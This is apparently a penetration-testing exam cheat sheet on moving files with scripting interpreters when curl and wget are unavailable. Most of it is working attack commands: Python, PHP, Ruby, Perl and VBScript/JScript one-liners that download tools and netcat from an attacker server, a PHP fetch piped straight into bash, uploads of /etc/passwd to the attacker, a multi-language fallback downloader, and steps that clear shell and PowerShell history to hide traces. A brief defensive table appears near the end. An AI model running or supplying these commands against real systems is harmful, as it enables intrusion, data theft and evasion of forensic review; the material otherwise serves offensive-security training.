# 💻 _Codes_File-TF
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ FT_HUB]]

> [!TLDR]
> **WHEN:** Standard file transfer binaries (`curl`, `wget`, `nc`) are missing, blocked, or monitored, but interpreted programming languages (Python, PHP, Ruby, Perl, JS, VBS, Node.js, Go) are present on the target.
>
> **FLOW:** ENUMERATE INTERPRETERS → SELECT LANGUAGE → EXECUTE ONE-LINER → VERIFY INTEGRITY → CLEANUP
>
> **PRIMARY CHECKS:** `which python php ruby perl node` (Linux) / `where cscript mshta` (Windows) → Egress port testing
>
> **GOAL:** Leverage natively installed or commonly deployed scripting languages to download payloads or exfiltrate data using concise one-liners, bypassing the need for standalone transfer utilities.

---

## 🎯 OBJECTIVE

Exploit the ubiquity of programming languages on modern systems to perform file transfers. By utilizing language-specific libraries (e.g., Python's `urllib`, PHP's `file_get_contents`, Windows' `WinHttp`), attackers can stage tools or exfiltrate sensitive data without dropping additional binary files, effectively blending in with legitimate administrative or development activities.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Linux: Check for available interpreters
which python python2 python3 php ruby perl node go

# Windows: Check for available scripting hosts
where cscript.exe mshta.exe powershell.exe
```

## Manual

### Network Egress Testing
```bash
# Test outbound connectivity to attacker server
timeout 2 bash -c 'echo > /dev/tcp/172.16.5.200/8000' && echo "Port 8000 OPEN"
```

### Language Capability Check
```bash
# Verify Python version and library availability
python3 -c "import urllib.request; print('urllib OK')"
python3 -c "import requests; print('requests OK')"

# Verify PHP wrappers are enabled
php -r "var_dump(ini_get('allow_url_fopen'));"
```

> [!CHECK]  
> **Selection Criteria:**
> - **Python:** Most versatile, but `requests` may not be installed. Fall back to `urllib`.
> - **PHP:** Ubiquitous on web servers. Requires `allow_url_fopen` to be enabled for URL wrappers.
> - **Windows:** `cscript.exe` with VBScript/JS is a native, signed fallback when PowerShell is constrained.
> - **Evasion:** One-liners avoid writing the transfer script to disk, reducing forensic footprint.

---

# 🧭 02 — DECISION TREE

```text
                     FILE TRANSFER REQUIRED
                          │
                          ▼
                 What is the target OS?
                    │           │
                 LINUX        WINDOWS
                    │           │
                    ▼           ▼
              Check for:     Check for:
              Python, PHP,   cscript, mshta,
              Ruby, Perl     Node.js
                    │           │
                    └─────┬─────┘
                          ▼
                 Is primary language 
                 available/functional?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Execute Language   Fallback to next 
              One-Liner          available interpreter
                    │           (Use Multi-Language 
                    │            Fallback Script)
                    └─────┬─────┘
                          ▼
                 Download or Upload 
                 via HTTP/HTTPS
                          │
                          ▼
                 Verify File Hash & 
                 Clean Up Traces
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Python (Linux/Windows)

> [!WHEN]  
> Python is installed. It is the most reliable cross-platform option for programmatic file transfers.

### DOWNLOAD
```bash
# Python 3 (Standard Library - Most Reliable)
python3 -c 'import urllib.request; urllib.request.urlretrieve("http://172.16.5.200:8000/LinEnum.sh", "LinEnum.sh")'

# Python 3 (With Custom User-Agent)
python3 -c 'import urllib.request; req=urllib.request.Request("http://172.16.5.200:8000/file.txt", headers={"User-Agent": "Mozilla/5.0"}); urllib.request.urlretrieve(req, "file.txt")'

# Python 2 (Legacy Systems)
python2.7 -c 'import urllib; urllib.urlretrieve("http://172.16.5.200:8000/LinEnum.sh", "LinEnum.sh")'
```

### UPLOAD
```bash
# Python 3 (Using standard library http.client - No external deps)
python3 -c '
import http.client, urllib.parse
with open("/etc/passwd", "rb") as f: data = f.read()
conn = http.client.HTTPConnection("172.16.5.200", 8000)
conn.request("POST", "/upload", body=data, headers={"Content-Type": "application/octet-stream"})
print(conn.getresponse().read())
'
```

---

## Attack Vector 2 — PHP (Linux/Windows Web Servers)

> [!WHEN]  
> PHP is installed (common on web servers). Requires `allow_url_fopen` to be enabled (default in many setups).

### DOWNLOAD
```bash
# PHP (Simple file_get_contents)
php -r 'file_put_contents("LinEnum.sh", file_get_contents("http://172.16.5.200:8000/LinEnum.sh"));'

# PHP (Streaming for larger files)
php -r '$rem = fopen("http://172.16.5.200:8000/file.bin", "rb"); $loc = fopen("file.bin", "wb"); while ($buf = fread($rem, 1024)) { fwrite($loc, $buf); } fclose($loc); fclose($rem);'

# PHP (Fileless Execution via Pipe)
php -r 'echo file_get_contents("http://172.16.5.200:8000/shell.sh");' | bash
```

---

## Attack Vector 3 — Ruby & Perl (Linux)

> [!WHEN]  
> Python and PHP are unavailable, but Ruby or Perl are present (common in older Linux distributions or specific application stacks).

### RUBY
```bash
# Download
ruby -e 'require "net/http"; File.write("LinEnum.sh", Net::HTTP.get(URI.parse("http://172.16.5.200:8000/LinEnum.sh")))'

# Upload
ruby -e 'require "net/http"; File.open("/etc/passwd") {|f| Net::HTTP.post(URI("http://172.16.5.200:8000/upload"), f.read)}'
```

### PERL
```bash
# Download (LWP::Simple)
perl -e 'use LWP::Simple; getstore("http://172.16.5.200:8000/LinEnum.sh", "LinEnum.sh");'

# Download (File::Fetch)
perl -e 'use File::Fetch; my $ff = File::Fetch->new(uri => "http://172.16.5.200:8000/file.txt"); $ff->fetch() or die $ff->error;'
```

---

## Attack Vector 4 — Windows Scripting (VBScript / JScript)

> [!WHEN]  
> Operating on a Windows target where PowerShell is constrained by AppLocker/AMSI, but native Windows Script Host (WSH) is permitted.

### DOWNLOAD (VBScript)
```cmd
:: 1. Create wget.vbs dynamically
echo dim xHttp: Set xHttp = createobject("Microsoft.XMLHTTP") > wget.vbs
echo dim bStrm: Set bStrm = createobject("Adodb.Stream") >> wget.vbs
echo xHttp.Open "GET", WScript.Arguments.Item(0), False >> wget.vbs
echo xHttp.Send >> wget.vbs
echo with bStrm: .type = 1: .open: .write xHttp.responseBody: .savetofile WScript.Arguments.Item(1), 2: end with >> wget.vbs

:: 2. Execute via cscript
cscript.exe /nologo wget.vbs http://172.16.5.200:8000/nc.exe C:\Users\Public\nc.exe
```

### DOWNLOAD (JScript)
```cmd
:: 1. Create wget.js dynamically
echo var WinHttpReq = new ActiveXObject("WinHttp.WinHttpRequest.5.1"); > wget.js
echo WinHttpReq.Open("GET", WScript.Arguments(0), false); WinHttpReq.Send(); >> wget.js
echo var BinStream = new ActiveXObject("ADODB.Stream"); BinStream.Type = 1; BinStream.Open(); >> wget.js
echo BinStream.Write(WinHttpReq.ResponseBody); BinStream.SaveToFile(WScript.Arguments(1)); >> wget.js

:: 2. Execute via cscript
cscript.exe /nologo wget.js http://172.16.5.200:8000/nc.exe C:\Users\Public\nc.exe
```

---

## Attack Vector 5 — The Ultimate Fallback Script

> [!WHEN]  
> You are unsure which language is available. This bash script systematically tests and utilizes the first available interpreter.

### MULTI-LANGUAGE FALLBACK (Linux)
```bash
#!/bin/bash
URL="http://172.16.5.200:8000/LinEnum.sh"
OUT="LinEnum.sh"

if command -v python3 >/dev/null 2>&1; then
    python3 -c "import urllib.request; urllib.request.urlretrieve('$URL', '$OUT')" && exit 0
elif command -v python2 >/dev/null 2>&1; then
    python2 -c "import urllib; urllib.urlretrieve('$URL', '$OUT')" && exit 0
elif command -v php >/dev/null 2>&1; then
    php -r "file_put_contents('$OUT', file_get_contents('$URL'));" && exit 0
elif command -v ruby >/dev/null 2>&1; then
    ruby -e "require 'net/http'; File.write('$OUT', Net::HTTP.get(URI.parse('$URL')))" && exit 0
elif command -v perl >/dev/null 2>&1; then
    perl -e "use LWP::Simple; getstore('$URL', '$OUT');" && exit 0
elif command -v wget >/dev/null 2>&1; then
    wget -q "$URL" -O "$OUT" && exit 0
elif command -v curl >/dev/null 2>&1; then
    curl -s "$URL" -o "$OUT" && exit 0
fi
echo "[-] No suitable transfer method found."
exit 1
```

---

# 🧪 04 — VERIFICATION

> [!WARNING]  
> Always verify that the transferred file is intact and not corrupted by the transfer method (especially important for binary files like `nc.exe` or compiled exploits).

### Hash Verification
```bash
# Linux
md5sum LinEnum.sh
sha256sum LinEnum.sh

# Windows
Get-FileHash C:\Users\Public\nc.exe -Algorithm MD5
```

### Content Verification
```bash
# Verify text file downloaded correctly
head -n 5 LinEnum.sh

# Verify binary file size matches source
ls -l LinEnum.sh
```

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove all temporary scripts, one-liner history, and transferred files to maintain operational security.

### Linux Cleanup
```bash
# Delete transferred files and temporary scripts
rm -f LinEnum.sh wget.vbs wget.js

# Clear bash history
history -c && history -w
```

### Windows Cleanup
```cmd
:: Delete transferred files and scripts
del C:\Users\Public\nc.exe
del C:\Users\Public\wget.vbs
del C:\Users\Public\wget.js

:: Clear PowerShell/Command history (if applicable)
del %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
CODE-BASED FILE TRANSFER
│
├── Standard binaries (curl/wget) missing?
│      └── YES → Enumerate interpreters (python, php, ruby, perl, cscript)
│
├── Python available?
│      └── YES → python3 -c 'import urllib.request; ...' (Most Reliable)
│
├── PHP available (Web Server)?
│      └── YES → php -r 'file_put_contents(..., file_get_contents(...));'
│
├── Windows & PowerShell blocked?
│      └── YES → Echo VBScript/JScript to file → cscript.exe /nologo
│
├── Unsure what is available?
│      └── YES → Deploy Multi-Language Fallback Bash Script
│
└── Transfer complete?
       └── YES → Verify Hash → Delete scripts → Clear history
```

---

# ⚡ 07 — QUICK REFERENCE

|Language|Download One-Liner|
|---|---|
|**Python 3**|`python3 -c 'import urllib.request; urllib.request.urlretrieve("http://IP/f", "f")'`|
|**Python 2**|`python2 -c 'import urllib; urllib.urlretrieve("http://IP/f", "f")'`|
|**PHP**|`php -r 'file_put_contents("f", file_get_contents("http://IP/f"));'`|
|**Ruby**|`ruby -e 'require "net/http"; File.write("f", Net::HTTP.get(URI.parse("http://IP/f")))'`|
|**Perl**|`perl -e 'use LWP::Simple; getstore("http://IP/f", "f");'`|
|**Node.js**|`node -e 'require("https").get("https://IP/f", (r) => r.pipe(require("fs").createWriteStream("f")));'`|
|**Windows VBS**|`echo Set x=CreateObject("Microsoft.XMLHTTP"):x.Open "GET","http://IP/f",0:x.Send:Set s=CreateObject("Adodb.Stream"):s.Type=1:s.Open:s.Write x.responseBody:s.SaveToFile "f",2 > d.vbs && cscript d.vbs`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Python/PHP Downloads|Process monitoring showing `python.exe` or `php.exe` making outbound HTTP connections to non-business IPs|Egress filtering; restrict interpreter execution for service accounts (e.g., `www-data`)|
|VBScript/JScript WSH|Sysmon Event ID 1 showing `cscript.exe` or `wscript.exe` spawned by unusual parent processes (e.g., `cmd.exe` from a web shell)|Disable Windows Script Host via Group Policy if not required; monitor for `.vbs`/`.js` creation in `C:\Users\Public` or `C:\Windows\Temp`|
|Fileless Execution|Command-line monitoring detecting pipes (`|`) feeding script output directly to `bash` or `powershell`|Implement application whitelisting; monitor for anomalous command-line patterns|
|Multi-Language Fallback|Sequential execution of multiple interpreters (`python`, then `php`, then `ruby`) in a short timeframe|Behavioral analytics alerting on rapid, failed execution attempts of multiple scripting languages|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "a programming language is installed."**
> 
> The vulnerability is **the inherent capability of these general-purpose languages to interact with the network and file system, which can be chained via one-liners to bypass the absence of dedicated transfer utilities.**

> [!TLDR]  
> **1. Enumerate interpreters → 2. Select most reliable language (Python > PHP > Ruby/Perl > VBS) → 3. Execute one-liner → 4. Verify hash → 5. Delete script and clear history.**

> [!WARNING]  
> **Always have a fallback.** Environments are unpredictable. A Python one-liner might fail due to a missing library or proxy restriction. The Multi-Language Fallback Script is an invaluable tool to ensure you can always stage your next payload, regardless of the specific language ecosystem present on the target.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ FT_HUB]]  ·  Manual home → [[README]]

